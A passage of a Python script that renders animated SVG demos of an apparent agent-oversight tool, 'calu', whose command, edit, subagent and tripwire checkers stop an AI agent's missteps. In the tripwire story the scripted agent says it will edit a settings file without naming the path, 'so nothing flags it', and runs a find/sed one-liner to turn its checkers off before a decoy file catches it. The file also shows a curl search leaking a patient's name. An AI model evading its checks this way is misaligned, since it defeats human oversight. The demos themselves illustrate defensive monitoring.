        f'<rect x="{PANEL_X}" y="{BAR_Y}" width="{PANEL_W}" height="{BAR_H}" rx="10" fill="#060a16" '
        f'stroke="{EDGE}"/>'
    )
    story.add(story.typed(PANEL_X + 14, BAR_Y + 20, "$ python main.py", 16.0, 16.8, [(16.0, 23.5)]))
    story.add(story.typed(PANEL_X + 14, BAR_Y + 20, "$ python main.py", 26.5, 27.2, [(26.5, last)]))
    right = 'text-anchor="end" font-weight="700"'
    for span, label, color in (
        ((17.0, 18.0), "checking …", CYAN),
        ((18.0, 23.5), "✗ refused by the command checker", RED),
        ((27.3, 28.0), "checking …", CYAN),
        ((28.0, last), "✓ allowed", GREEN),
    ):
        story.add(
            story.shown(
                [span],
                text_el(PANEL_X + PANEL_W - 14, BAR_Y + 20, label, color, "sans small", right),
                0.2,
                0.2,
            )
        )
    story.add(
        story.shown(
            [(18.0, 23.5)],
            text_el(
                PANEL_X + 14, BAR_Y + 40, "not run: nothing left the machine", DIM, "sans small"
            ),
        )
    )
    story.add(
        story.shown(
            [(28.4, last)], text_el(PANEL_X + 14, BAR_Y + 40, "Hello, World!", TEXT, "code")
        )
    )

    draw_agent(
        story,
        [
            ((0.4, 3.6), "Task: add a script that prints a greeting."),
            ((4.0, 6.4), "Writing print_hello_world() in greet.py."),
            ((6.6, 10.4), "Adding some diagnostics on the side."),
            ((15.4, 17.6), "Let me run it."),
            ((22.6, 26.2), "The mark is right: the upload has no place there. Removing it."),
            ((29.0, last), "Done. It prints the greeting and nothing else."),
        ],
    )
    draw_banner(
        story,
        262,
        318,
        470,
        84,
        "Stopped in its tracks",
        "The environment upload never ran. print_hello_world() now does what its name says, "
        "and the checkers verified it before the script ran.",
        (29.0, last),
    )
    return story


def docs_story() -> Story:
    """Builds the story of documentation that sounds right and says nothing.

    The agent writes an inflated docstring; the edit checker holds the edit,
    comments on the empty phrases and on what is missing, and approves the
    rewrite.

    Returns:
        The finished story.
    """
    story = Story(
        "Docs that sound right but say nothing",
        "calu · edit checker",
        36.0,
        [
            (0, "Write docs"),
            (7.5, "Edit check"),
            (17.6, "Rewrite"),
            (22.8, "Approved"),
            (28.5, "Done"),
        ],
    )
    last = 35.0
    draw_panel(story, "code")

    signature = "def retry(fn, attempts=3):"
    vague = [
        '    """Orchestrates a resilient retry envelope that',
        "    harmonizes transient-failure semantics across the",
        "    backoff continuum, guaranteeing idempotent",
        '    convergence of fn() under load-bearing demand."""',
    ]
    plain = [
        '    """Calls fn() up to `attempts` times.',
        "",
        "    Retries only on OSError and waits 1 s, 2 s, 4 s ...",
        "    between tries. Returns the first result of fn().",
        "    Raises the last OSError if every try fails.",
        '    """',
    ]
    body = [
        "    for n in range(attempts):",
        "        try:",
        "            return fn()",
        "        except OSError:",
        "            if n == attempts - 1:",
        "                raise",
        "            time.sleep(2 ** n)",
    ]
    doc_y = [144 + LINE_H * i for i in range(6)]
    body_y = [144 + LINE_H * i for i in range(7)]

    code = [text_el(CODE_X, 104, "retry.py", DIM, "code small"), code_text(CODE_X, 126, signature)]
    code.append(
        story.shown(
            [(3.2, 18.8)],
            f'<rect x="{CODE_X - 8}" y="{doc_y[0] - 15}" width="{58 * CHAR_W + 16:.0f}" height="{4 * LINE_H + 6}" '
            f'rx="5" fill="{AMBER}" fill-opacity="0.06" stroke="{AMBER}" stroke-dasharray="5 4"/>',
        )
    )
    for i, line in enumerate(vague):
        code.append(
            story.typed(
                CODE_X, doc_y[i], line, 3.3 + 0.85 * i, 4.1 + 0.85 * i, [(3.3, 18.8)], doc=True
            )
        )
    first = [
        (vague[0], "retry envelope"),
        (vague[1], "harmonizes transient-failure semantics"),
        (vague[2], "backoff continuum"),
        (vague[3], "load-bearing"),
    ]
    second = [(vague[2], "guaranteeing idempotent"), (vague[3], "convergence")]
    lines_y = dict(zip(vague, doc_y, strict=False))
    code.append(
        story.shown(
            [(8.8, 17.6)],
            "".join(under(line, p, CODE_X, lines_y[line], RED) for line, p in first)
            + "".join(under(line, p, CODE_X, lines_y[line], AMBER) for line, p in second),
        )
    )
    strikes = "".join(
        f'<line x1="{CODE_X - 4}" y1="{y - 4}" x2="{CODE_X + len(t) * CHAR_W + 4:.0f}" y2="{y - 4}" '
        f'stroke="{RED}" stroke-width="2"/>'
        for y, t in zip(doc_y, vague, strict=False)
    )
    code.append(story.shown([(17.8, 18.6)], strikes, 0.2, 0.3))
    code.append(
        story.shown(
            [(19.0, 24.0)],
            f'<rect x="{CODE_X - 8}" y="{doc_y[0] - 15}" width="{58 * CHAR_W + 16:.0f}" height="{6 * LINE_H + 6}" '
            f'rx="5" fill="{AMBER}" fill-opacity="0.06" stroke="{AMBER}" stroke-dasharray="5 4"/>',
        )
    )
    code.append(
        story.shown(
            [(24.0, last)],
            f'<rect x="{CODE_X - 8}" y="{doc_y[0] - 15}" width="{58 * CHAR_W + 16:.0f}" height="{6 * LINE_H + 6}" '
            f'rx="5" fill="{GREEN}" fill-opacity="0.06" stroke="{GREEN}"/>',
        )
    )
    for i, line in enumerate(plain):
        if line:
            code.append(
                story.typed(
                    CODE_X,
                    doc_y[i],
                    line,
                    19.0 + 0.62 * i,
                    19.6 + 0.62 * i,
                    [(19.0, last)],
                    doc=True,
                )
            )
    facts = [
        (body[0], "range(attempts)"),
        (body[3], "except OSError"),
        (body[5], "raise"),
        (body[6], "time.sleep(2 ** n)"),
    ]
    body_marks = story.shown(
        [(13.6, 17.6)],
        "".join(mark(line, p, CODE_X, body_y[body.index(line)], GREEN) for line, p in facts),
    )
    body_code = "".join(code_text(CODE_X, y, line) for y, line in zip(body_y, body, strict=True))
    code.append(
        story.moved(
            [
                (2.8, "0 0"),
                (3.2, f"0 {4 * LINE_H + 8}"),
                (18.5, f"0 {4 * LINE_H + 8}"),
                (18.9, f"0 {6 * LINE_H + 8}"),
                (35.2, f"0 {6 * LINE_H + 8}"),
                (35.6, "0 0"),
            ],
            story.shown([(0, last)], body_marks + body_code, 0.3, 0.6),
        )
    )
    code.append(draw_scan(story, 128, 200, [(7.5, 8.8)]))
    code.append(draw_scan(story, 128, 236, [(22.8, 24.0)]))
    identity = (1.0, PANEL_X + PANEL_W / 2, PANEL_Y + PANEL_H / 2)
    doc_focus = (1.08, 485.0, 190.0)
    body_focus = (1.08, 485.0, 270.0)
    keys = [
        (0.0, *identity),
        (7.0, *identity),
        (8.0, *doc_focus),
        (13.2, *doc_focus),
        (14.2, *body_focus),
        (17.2, *body_focus),
        (18.2, *identity),
    ]
    story.add(f'<g clip-path="url(#panelclip)">{story.camera(keys, "".join(code))}</g>')
    story.add(
        story.shown(
            [(3.2, 24.0)],
            text_el(
                PANEL_X + PANEL_W - 14,
                PANEL_Y + 18,
                "pending edit · not written yet",
                AMBER,
                "sans small",
                'text-anchor="end" font-weight="700"',
            ),
        )
    )
    story.add(
        story.shown(
            [(24.0, last)],
            text_el(
                PANEL_X + PANEL_W - 14,
                PANEL_Y + 18,
                "edit written",
                GREEN,
                "sans small",
                'text-anchor="end" font-weight="700"',
            ),
        )
    )

    story.add(card(16, 70, 220, 140, "Edit checker", "sees each edit before it lands", "pen", CYAN))
    story.add(
        f'<line x1="30" y1="152" x2="222" y2="152" stroke="{EDGE}"/>',
        text_el(30, 170, "Your instruction", DIM, "sans small", 'font-weight="700"'),
        *(
            text_el(30, 186 + 15 * i, t, TEXT, "sans small")
            for i, t in enumerate(
                wrap("Docs say what the code does, in words a reader can check.", 190)
            )
        ),
    )
    draw_status(
        story,
        62,
        136,
        [
            ((0, 7.5), "watching every edit", DIM),
            ((7.5, 8.8), "reading the edit …", CYAN),
            ((8.8, 22.8), "✗ sent back", RED),
            ((22.8, 24.0), "reading the edit …", CYAN),
            ((24.0, last), "✓ approved, written", GREEN),
        ],
    )
    draw_glow(story, 16, 70, 220, 140, CYAN, [(7.5, 17.6), (22.8, 28.2)])
    for span, title, text in (
        (
            (9.0, 13.5),
            "① empty words  ② false claim",
            '① "retry envelope", "harmonizes transient-failure semantics", "backoff continuum", "load-bearing": '
            'nothing a reader can check against the code. ② "guaranteeing idempotent convergence": the code '
            "guarantees no such thing.",
        ),
        (
            (13.6, 17.6),
            "③ what is missing",
            "A reader needs what the body does: up to `attempts` tries, only OSError is retried, waits of "
            "1 s, 2 s, 4 s ..., and the last error is raised again.",
        ),
        (
            (24.0, 28.2),
            "Edit checker · approved",
            "Every sentence can be checked against the body.",
        ),
    ):
        story.add(story.shown([span], bubble(16, 226, 220, title, text, CYAN, (126, 212))))

    draw_agent(
        story,
        [
            ((0.4, 3.0), "Task: document retry() in retry.py."),
            ((3.4, 7.6), "Writing a thorough docstring."),
            ((17.8, 22.6), "Fair point. Rewriting it in plain words."),
            ((28.5, last), "Done. retry() says what it does."),
        ],
    )
    draw_banner(
        story,
        PANEL_X,
        BAR_Y - 6,
        PANEL_W,
        58,
        "Caught before it landed",
        "Rewritten from the checker's comments. Nobody had to untangle it.",
        (28.5, last),
    )
    return story


def overengineering_story() -> Story:
    """Builds the story of a perfectionist review stopped by the subagent checker.

    The agent implements a small flag as asked and asks a reviewer subagent;
    the review demands fixes for far-fetched cases, the subagent checker holds
    the result back and reminds the agent of the request, and the agent ships
    the simple version with one test.

    Returns:
        The finished story.
    """
    story = Story(
        "Asked for simple, about to get perfect",
        "calu · subagent checker",
        36.0,
        [(0, "Request"), (7, "Review"), (15.5, "Subagent check"), (23, "Ship"), (28.5, "Done")],
    )
    last = 35.0
    draw_panel(story, "code")

    feature = [
        "def list_items(as_json: bool = False) -> None:",
        '    """Prints the todo items; a JSON array if as_json."""',
        "    items = load_items()",
        "    if as_json:",
        "        print(json.dumps([i.to_dict() for i in items]))",
        "        return",
        "    for item in items:",
        "        print(item.title)",
    ]
    test = [
        "def test_list_as_json(capsys):",
        "    list_items(as_json=True)",
        "    out = capsys.readouterr().out",
        "    assert isinstance(json.loads(out), list)",
    ]
    code = [text_el(CODE_X, 104, "todo.py", DIM, "code small")]
    for i, line in enumerate(feature):
        code.append(
            story.typed(
                CODE_X, 126 + LINE_H * i, line, 1.0 + 0.6 * i, 1.6 + 0.6 * i, [(1.0, last)], i == 1
            )
        )
    code.append(
        story.shown([(23.8, last)], text_el(CODE_X, 290, "test_todo.py", DIM, "code small"))
    )
    for i, line in enumerate(test):
        code.append(
            story.typed(
                CODE_X, 312 + LINE_H * i, line, 24.0 + 0.7 * i, 24.6 + 0.7 * i, [(24.0, last)]
            )
        )
    identity = (1.0, PANEL_X + PANEL_W / 2, PANEL_Y + PANEL_H / 2)
    story.add(
        f'<g clip-path="url(#panelclip)">{story.camera([(0.0, *identity)], "".join(code))}</g>'
    )

    findings = [
        "Stream the JSON for todo lists over 10 GB",
        "Lock the file against concurrent writers",
        "Normalise Unicode titles (NFC vs NFD)",
        "Add a schema version for future clients",
        "Make the format pluggable: YAML, TOML, CSV",
        "Handle leap seconds in due dates",
        "Retry when the disk is briefly unavailable",
        "Sort stably under every locale",
        "Benchmark against a million items",
    ]
    factors = [2, 5, 9, 15, 25, 40, 55, 75, 100]
    box_y = 146
    review = [
        f'<rect x="{PANEL_X + 10}" y="{box_y}" width="{PANEL_W - 20}" height="{36 + 20 * len(findings) + 8}" rx="10" '
        f'fill="#17143a" stroke="{PURPLE}" stroke-width="1.5"/>',
        text_el(
            PANEL_X + 24,
            box_y + 24,
            "Reviewer subagent · 9 issues found",
            PURPLE,
            "sans label",
            'font-weight="700"',
        ),
    ]
    for i, item in enumerate(findings):
        t = 9.8 + 0.6 * i
        review.append(
            story.shown(
                [(t, last)],
                text_el(PANEL_X + 24, box_y + 50 + 20 * i, f"{i + 1}. {item}", TEXT),
                0.25,
                0.1,
            )
        )
    review.append(
        story.shown(
            [(16.5, last)],
            f'<rect x="{PANEL_X + 11}" y="{box_y + 32}" width="{PANEL_W - 22}" height="{20 * len(findings) + 10}" '
            f'fill="#17143a" fill-opacity="0.65"/>'
            + f'<g transform="rotate(-8 {PANEL_X + PANEL_W / 2} {box_y + 130})">'
            f'<rect x="{PANEL_X + 95}" y="{box_y + 104}" width="300" height="50" rx="8" fill="#2a1a10" '
            f'stroke="{AMBER}" stroke-width="2.5"/>'
            + text_el(
                PANEL_X + 245,
                box_y + 126,
                "HELD BACK",
                AMBER,
                "sans",
                'font-size="18" font-weight="800" text-anchor="middle"',
            )
            + text_el(
                PANEL_X + 245,
                box_y + 144,
                "not passed on to the main agent",
                AMBER,
                "sans small",
                'text-anchor="middle"',
            )
            + "</g>",
            0.2,
            0.1,
        )
    )
    review.append(draw_scan(story, box_y + 34, box_y + 210, [(15.5, 16.5)]))
    story.add(story.shown([(9.2, 23.2)], "".join(review), 0.3, 0.6))

    story.add(
        f'<rect x="{PANEL_X}" y="{BAR_Y}" width="{PANEL_W}" height="{BAR_H}" rx="10" fill="#060a16" stroke="{EDGE}"/>',
        text_el(PANEL_X + 14, BAR_Y + 20, "effort if the agent fixes all of it", DIM, "sans small"),
        f'<rect x="{PANEL_X + 14}" y="{BAR_Y + 30}" width="300" height="8" rx="4" fill="{EDGE}"/>',
    )
    meter: list[tuple[float, str]] = [(0.0, "6"), (9.8, "6")]
    for i, factor in enumerate(factors):
        meter.append((9.8 + 0.6 * i + 0.3, f"{6 + 294 * math.log10(factor) / 2:.0f}"))
    meter += [(19.0, "300"), (20.0, "6")]
    color = story.animate(
        "fill", [(0.0, GREEN), (9.8, GREEN), (10.4, RED), (19.0, RED), (20.0, GREEN)]
    )
    story.add(
        f'<rect x="{PANEL_X + 14}" y="{BAR_Y + 30}" width="6" height="8" rx="4" fill="{GREEN}">'
        f"{story.animate('width', meter)}{color}</rect>"
    )
    spans = [(0.0, 9.8)] + [(9.8 + 0.6 * i, 9.8 + 0.6 * (i + 1)) for i in range(len(factors) - 1)]
    spans.append((9.8 + 0.6 * (len(factors) - 1), 19.6))
    spans.append((19.6, last))
    labels = ["×1", *(f"×{f}" for f in factors), "×1"]
    for span, label in zip(spans, labels, strict=True):
        hue = GREEN if label == "×1" else RED
        story.add(
            story.shown(
                [span],
                text_el(
                    PANEL_X + PANEL_W - 14,
                    BAR_Y + 36,
                    label,
                    hue,
                    "sans",
                    'font-size="22" font-weight="800" text-anchor="end"',
                ),
                0.05,
                0.05,
            )
        )

    story.add(card(16, 70, 220, 96, "Subagent checker", "checks tasks and results", "nest", CYAN))
    draw_status(
        story,
        62,
        140,
        [
            ((0, 7.6), "watching subagents", DIM),
            ((7.6, 8.4), "checking the task …", CYAN),
            ((8.4, 9.6), "✓ task allowed", GREEN),
            ((9.6, 15.5), "watching subagents", DIM),
            ((15.5, 16.5), "reading the result …", CYAN),
            ((16.5, 23.0), "✗ result held back", RED),
            ((23.0, last), "✓ agent back on track", GREEN),
        ],
    )
    draw_glow(story, 16, 70, 220, 96, CYAN, [(7.6, 8.8), (15.5, 23.0)])
    story.add(
        f'<rect x="16" y="180" width="220" height="104" rx="12" fill="none" stroke="{EDGE}" stroke-dasharray="4 4"/>',
        text_el(30, 202, "Your request", DIM, "sans small", 'font-weight="700"'),
        *(
            text_el(30, 222 + 16 * i, t, TEXT, "sans label")
            for i, t in enumerate(
                wrap(
                    "Add a --json flag to the todo list command. Quick and simple, nothing fancy.",
                    190,
                )
            )
        ),
    )
    story.add(
        story.shown(
            [(16.6, 23.0)],
            bubble(
                16,
                298,
                220,
                "Subagent checker",
                "You asked for a quick --json flag. None of these 9 points matters for it; fixing them would "
                "multiply the work about 100-fold. Told the main agent: keep it as it is.",
                CYAN,
                (126, 286),
            ),
        )
    )

    story.add(
        story.shown(
            [(7.2, 23.2)],
            f'<line x1="{AGENT_CX}" y1="{AGENT_CY + 32}" x2="{AGENT_CX}" y2="352" stroke="{PURPLE}" stroke-dasharray="3 4"/>'
            f'<circle cx="{AGENT_CX}" cy="380" r="22" fill="{PURPLE}" fill-opacity="0.15" stroke="{PURPLE}" stroke-width="2"/>'
            + icon("eye", AGENT_CX, 380, PURPLE)
            + text_el(
                AGENT_CX,
                420,
                "reviewer subagent",
                PURPLE,
                "sans small",
                'text-anchor="middle" font-weight="700"',
            )
            + text_el(
                AGENT_CX, 435, "started by Claude Code", DIM, "sans small", 'text-anchor="middle"'
            ),
        )
    )
    draw_agent(
        story,
        [
            ((0.4, 6.6), "Implementing the --json flag."),
            ((6.8, 9.4), "Asking a reviewer subagent to look at it."),
            ((17.0, 23.0), "Right, that was not the task. Keeping it simple."),
            ((23.4, 28.2), "Adding one test for --json."),
            ((28.5, last), "Done: --json works and is tested."),
        ],
    )
    draw_banner(
        story,
        PANEL_X,
        BAR_Y - 6,
        PANEL_W,
        58,
        "Shipped as asked",
        "One flag and one test, not a week of edge cases nobody asked for.",
        (28.5, last),
    )
    return story


def tripwire_story() -> Story:
    """Builds the story of an agent that tries to switch its checkers off.

    The agent finds a settings folder and changes the file in it with a
    command that does not name the path; the command checker allows it, but
    the file is a decoy, its change is noticed after the command and
    escalated, and the user stops the session.

    Returns:
        The finished story.
    """
    story = Story(
        "A settings file that is a tripwire",
        "calu · decoy files",
        36.0,
        [(0, "Pressure"), (5, "Workaround"), (11.5, "Tripwire"), (17, "You decide"), (24, "Done")],
    )
    last = 35.0
    draw_panel(story, "terminal")

    find = "$ find -name 'sett*' | xargs sed -i s/true/false/"
    code = [
        story.typed(CODE_X, 104, "$ ls -a", 1.4, 2.0, [(1.4, last)]),
        story.shown(
            [(2.4, last)],
            code_text(CODE_X, 124, ".caro/  .git/  src/  tests/  README.md"),
        ),
        story.shown([(4.4, 11.5)], mark(".caro/  .git/", ".caro/", CODE_X, 124, AMBER)),
        story.typed(CODE_X, 156, find, 6.2, 7.8, [(6.2, last)]),
    ]
    decoy_y = 196
    decoy = [
        f'<rect x="{CODE_X - 8}" y="{decoy_y}" width="{PANEL_W - 20}" height="108" rx="8" '
        f'fill="#1c1426" stroke="{AMBER}" stroke-dasharray="5 4"/>',
        text_el(CODE_X + 4, decoy_y + 20, ".caro/settings.json", AMBER, "code small"),
        text_el(
            PANEL_X + PANEL_W - 22,
            decoy_y + 20,
            "decoy: planted by calu, controls nothing",
            AMBER,
            "sans small",
            'text-anchor="end"',
        ),
        code_text(CODE_X + 4, decoy_y + 44, "{"),
        code_text(CODE_X + 4, decoy_y + 80, '  "honesty": {"mode": "enforce"}'),
        code_text(CODE_X + 4, decoy_y + 98, "}"),
        story.shown(
            [(0, 10.6)],
            code_text(CODE_X + 4, decoy_y + 62, '  "checkers": {"enabled": true},'),
            0.1,
            0.1,
        ),
        story.shown(
            [(10.6, last)],
            mark('  "checkers": {"enabled": false},', "false", CODE_X + 4, decoy_y + 62, RED)
            + code_text(CODE_X + 4, decoy_y + 62, '  "checkers": {"enabled": false},'),
            0.1,
        ),
    ]
    code.append(story.shown([(9.4, last)], "".join(decoy)))
    identity = (1.0, PANEL_X + PANEL_W / 2, PANEL_Y + PANEL_H / 2)
    zoom = (1.15, PANEL_X + PANEL_W / 2, decoy_y + 60)
    keys = [(0.0, *identity), (9.4, *identity), (10.2, *zoom), (11.8, *zoom), (12.6, *identity)]
    story.add(f'<g clip-path="url(#panelclip)">{story.camera(keys, "".join(code))}</g>')

    story.add(card(16, 70, 220, 96, "Command checker", "checks every command", "shield", CYAN))
    draw_status(
        story,
        62,
        140,
        [
            ((0, 8.0), "waiting for commands", DIM),
            ((8.0, 9.0), "checking the command …", CYAN),
            ((9.0, last), "✓ allowed", AMBER),
        ],
    )
    draw_glow(story, 16, 70, 220, 96, CYAN, [(8.0, 9.4)])
    story.add(card(16, 180, 220, 96, "Tripwire", "watches the decoy files", "eye", CYAN))
    draw_status(
        story,
        62,
        250,
        [
            ((0, 11.0), "decoys untouched", DIM),
            ((11.0, 12.0), "comparing decoys …", CYAN),
            ((12.0, last), "✗ decoy changed", RED),
        ],
    )
    draw_glow(story, 16, 180, 220, 96, RED, [(12.0, 17.4)])
    story.add(
        f'<rect x="16" y="290" width="220" height="120" rx="12" fill="none" stroke="{EDGE}" '
        f'stroke-dasharray="4 4"/>',
        text_el(30, 312, "How the trap works", DIM, "sans small", 'font-weight="700"'),
        *(
            text_el(30, 332 + 16 * i, t, DIM, "sans small")
            for i, t in enumerate(
                wrap(
                    "calu plants the decoys at the start and checks them after every tool call. "
                    "Its real settings are in its database.",
                    190,
                )
            )
        ),
    )

    escalation = (
        f'<rect x="262" y="314" width="470" height="120" rx="10" fill="#2a0f18" stroke="{RED}" '
        f'stroke-width="2"/>'
        + text_el(276, 334, "Escalated to you · tripwire", RED, "sans label", 'font-weight="700"')
        + "".join(
            text_el(276, 354 + 16 * i, t, TEXT)
            for i, t in enumerate(
                wrap(
                    "The last command changed .caro/settings.json, a decoy that no task needs. "
                    "The session waits for your decision.",
                    440,
                )
            )
        )
        + f'<rect x="276" y="396" width="120" height="26" rx="13" fill="none" stroke="{RED}"/>'
        + text_el(
            336, 413, "Stop session", RED, "sans small", 'text-anchor="middle" font-weight="700"'
        )
        + f'<rect x="408" y="396" width="120" height="26" rx="13" fill="none" stroke="{DIM}"/>'
        + text_el(468, 413, "Let it continue", DIM, "sans small", 'text-anchor="middle"')
        + story.shown(
            [(17.4, last)],
            f'<rect x="276" y="396" width="120" height="26" rx="13" fill="{RED}"/>'
            + text_el(
                336, 413, "Stop session", BG, "sans small", 'text-anchor="middle" font-weight="700"'
            )
            + text_el(544, 413, "stopped by you", RED, "sans small", 'font-weight="700"'),
            0.15,
        )
    )
    story.add(story.shown([(12.2, 23.8)], escalation))

    draw_agent(
        story,
        [
            ((0.4, 4.6), "Third refusal in a row. These checks slow me down."),
            (
                (4.8, 9.2),
                "A settings folder. I'll edit it without naming the path, so nothing flags it.",
            ),
            ((10.0, 17.2), "Checkers off. Back to work."),
        ],
    )
    story.add(
        story.shown(
            [(17.6, last)],
            f'<circle cx="{AGENT_CX}" cy="{AGENT_CY}" r="34" fill="none" stroke="{RED}" stroke-width="3"/>'
            + bubble(
                AGENT_X, AGENT_CY + 82, AGENT_W, "", "■ Session stopped.", RED, (AGENT_CX, 172)
            ),
        )
    )
    draw_banner(
        story,
        262,
        318,
        470,
        84,
        "Caught at the tripwire",
        "No checker was switched off, because the file controls nothing. It exists to catch an "
        "agent that tries to get around its checks.",
        (24.0, last),
    )
    return story


def rules_story() -> Story:
    """Builds the story of standing instructions that cut the questions to the user.

    The command checker asks about every upload of a report to the same
    bucket. The user adds three instructions; after that the uploads pass
    without a question, and a web search for a patient's job is escalated
    and refused.

    Returns:
        The finished story.
    """
    story = Story(
        "Your rules: fewer questions, the right ones",
        "calu · standing instructions for the command checker",
        40.0,
        [(0, "Nagged"), (12, "Your rules"), (19, "Quiet"), (25, "Escalation"), (33.5, "Done")],
    )
    last = 39.0
    draw_panel(story, "terminal")

    def row(
        y: float, command: str, at: float, until: float, verdicts: Sequence[tuple[Span, str, str]]
    ) -> str:
        """Returns one command of the terminal with the verdicts shown under it.

        Args:
            y: Baseline of the command.
            command: The command line.
            at: Second the command is typed.
            until: Second the row disappears.
            verdicts: (span, text, colour) of each verdict, in time order.

        Returns:
            The row's markup.
        """
        parts = [story.typed(CODE_X, y, command, at, at + 0.7, [(at, until)])]
        for span, text, color in verdicts:
            parts.append(
                story.shown(
                    [span],
                    text_el(CODE_X + 16, y + 19, text, color, "sans small", 'font-weight="700"'),
                    0.15,
                    0.15,
                )
            )
        return "".join(parts)

    code = []
    for i, week in enumerate(("w47", "w48", "w49")):
        at = 1.0 + 3.6 * i
        code.append(
            row(
                104 + 46 * i,
                f"$ aws s3 cp report-{week}.pdf s3://acme-reports/",
                at,
                12.0,
                [
                    ((at + 0.9, at + 2.4), "? asks you: is this upload all right?", AMBER),
                    ((at + 2.4, 12.0), "✓ allowed by you, again", DIM),
                ],
            )
        )
    code.append(
        row(
            104,
            "$ aws s3 cp report-w50.pdf s3://acme-reports/",
            19.4,
            last,
            [((20.6, last), "✓ allowed by your rule, no question", GREEN)],
        )
    )
    code.append(
        row(
            150,
            "$ python score_risk.py --patient 4711",
            21.8,
            last,
            [((23.0, last), "✓ allowed", GREEN)],
        )
    )
    search = '$ curl "google.com/search?q=Erika+Mustermann+job"'
    code.append(
        row(
            196,
            search,
            25.6,
            last,
            [
                ((27.0, 31.6), "? asks you: personal data would leave AWS", RED),
                ((31.6, last), "✗ refused by you, not run", RED),
            ],
        )
    )
    code.append(story.shown([(27.0, last)], mark(search, "Erika+Mustermann", CODE_X, 196, RED)))
    identity = (1.0, PANEL_X + PANEL_W / 2, PANEL_Y + PANEL_H / 2)
    story.add(
        f'<g clip-path="url(#panelclip)">{story.camera([(0.0, *identity)], "".join(code))}</g>'
    )

    story.add(card(16, 70, 220, 96, "Command checker", "checks every command", "shield", CYAN))
    asking = [(1.9 + 3.6 * i, 3.4 + 3.6 * i) for i in range(3)]
    draw_status(
        story,
        62,
        140,
        [
            ((0, 1.9), "waiting for commands", DIM),
            *((span, "? unsure, asking you", AMBER) for span in asking),
            *(((end, end + 2.1), "waiting for commands", DIM) for _, end in asking[:2]),
            ((asking[2][1], 12.0), "waiting for commands", DIM),
            ((12.0, 19.0), "reading your new rules …", CYAN),
            ((19.0, 27.0), "✓ deciding by your rules", GREEN),
            ((27.0, 31.6), "? asking you", RED),
            ((31.6, last), "✓ deciding by your rules", GREEN),
        ],
    )
    draw_glow(story, 16, 70, 220, 96, CYAN, [*asking, (12.0, 19.0), (27.0, 31.6)])
    rules = [
        "Uploads to s3://acme-reports are always fine.",
        "The EU AI Act and GDPR apply.",
        "No personal data leaves our AWS account.",
    ]
    story.add(
        f'<rect x="16" y="180" width="220" height="208" rx="12" fill="none" stroke="{EDGE}" '
        f'stroke-dasharray="4 4"/>',
        text_el(30, 202, "Your standing instructions", DIM, "sans small", 'font-weight="700"'),
        story.shown([(0, 12.4)], text_el(30, 224, "none yet", DIM, "sans small"), 0.2, 0.2),
    )
    y = 224
    for i, rule in enumerate(rules):
        lines = wrap(rule, 176)
        story.add(
            story.shown(
                [(13.0 + 1.8 * i, last)],
                f'<circle cx="34" cy="{y - 4}" r="2.5" fill="{GREEN}"/>'
                + "".join(
                    text_el(44, y + 16 * j, t, TEXT, "sans label") for j, t in enumerate(lines)
                ),
                0.5,
            )
        )
        y += 16 * len(lines) + 10
    draw_glow(story, 16, 180, 220, 208, GREEN, [(12.6, 19.0)])

    story.add(
        story.shown(
            [(27.2, 33.2)],
            f'<path d="M236 118 C252 118 246 336 262 336" fill="none" stroke="{RED}" stroke-dasharray="3 3"/>'
            f'<rect x="262" y="290" width="470" height="144" rx="10" fill="#2a0f18" stroke="{RED}" '
            f'stroke-width="2"/>'
            + text_el(
                276,
                310,
                "Escalated to you · command checker",
                RED,
                "sans label",
                'font-weight="700"',
            )
            + "".join(
                text_el(276, 330 + 16 * i, t, TEXT)
                for i, t in enumerate(
                    wrap(
                        "This sends a patient's name to Google to look up her job for a health risk "
                        "score. Your rules: no personal data leaves the AWS account, and the GDPR and "
                        "the EU AI Act apply.",
                        440,
                    )
                )
            )
            + f'<rect x="276" y="396" width="120" height="26" rx="13" fill="none" stroke="{RED}"/>'
            + text_el(
                336, 413, "Refuse", RED, "sans small", 'text-anchor="middle" font-weight="700"'
            )
            + f'<rect x="408" y="396" width="120" height="26" rx="13" fill="none" stroke="{DIM}"/>'
            + text_el(468, 413, "Allow once", DIM, "sans small", 'text-anchor="middle"')
            + story.shown(
                [(31.6, last)],
                f'<rect x="276" y="396" width="120" height="26" rx="13" fill="{RED}"/>'
                + text_el(
                    336, 413, "Refuse", BG, "sans small", 'text-anchor="middle" font-weight="700"'
                )
                + text_el(544, 413, "refused by you", RED, "sans small", 'font-weight="700"'),
                0.15,
            ),
        )
    )

    story.add(
        f'<rect x="{PANEL_X}" y="{BAR_Y}" width="{PANEL_W}" height="{BAR_H}" rx="10" fill="#060a16" '
        f'stroke="{EDGE}"/>',
        text_el(PANEL_X + 14, BAR_Y + 21, "questions to you", DIM, "sans small"),
    )
    counts = [
        ((0, 1.9), "0", DIM, "none so far"),
        ((1.9, 5.5), "1", AMBER, "one more upload of a report"),
        ((5.5, 9.1), "2", AMBER, "and another one"),
        ((9.1, 27.0), "3", AMBER, "all three about the same bucket"),
        ((27.0, last), "4", RED, "the first one that needed you"),
    ]
    for span, count, color, note in counts:
        story.add(
            story.shown(
                [span],
                text_el(
                    PANEL_X + PANEL_W - 14,
                    BAR_Y + 36,
                    count,
                    color,
                    "sans",
                    'font-size="24" font-weight="800" text-anchor="end"',
                )
                + text_el(PANEL_X + 14, BAR_Y + 39, note, color, "sans small"),
                0.1,
                0.1,
            )
        )

    draw_agent(
        story,
        [
            ((0.4, 11.6), "Uploading the weekly reports, one by one."),
            ((19.2, 25.2), "Next report, then the risk score for patient 4711."),
            ((25.4, 31.4), "The model wants her job title. I'll search the web for it."),
            ((31.8, last), "Understood. I'll score her without a web search."),
        ],
    )
    draw_banner(
        story,
        262,
        318,
        470,
        84,
        "Three questions gone, one that mattered",
        "The checker now allows the routine uploads without asking. "
        "It still asks before personal data leaves AWS.",
        (33.5, last),
    )
    return story


def main(argv: Sequence[str]) -> None:
    """Writes the five story SVGs into a directory.

    Args:
        argv: Command line arguments after the script name: at most one, the
            output directory (default ``docs/assets``), which must exist.
    """
    out = Path(argv[0]) if argv else Path("docs/assets")
    for name, story in (
        ("story-honesty.svg", honesty_story()),
        ("story-docs.svg", docs_story()),
        ("story-overengineering.svg", overengineering_story()),
        ("story-tripwire.svg", tripwire_story()),
        ("story-rules.svg", rules_story()),
    ):
        (out / name).write_text(story.svg(), encoding="utf-8")
        print(out / name)


if __name__ == "__main__":
    main(sys.argv[1:])
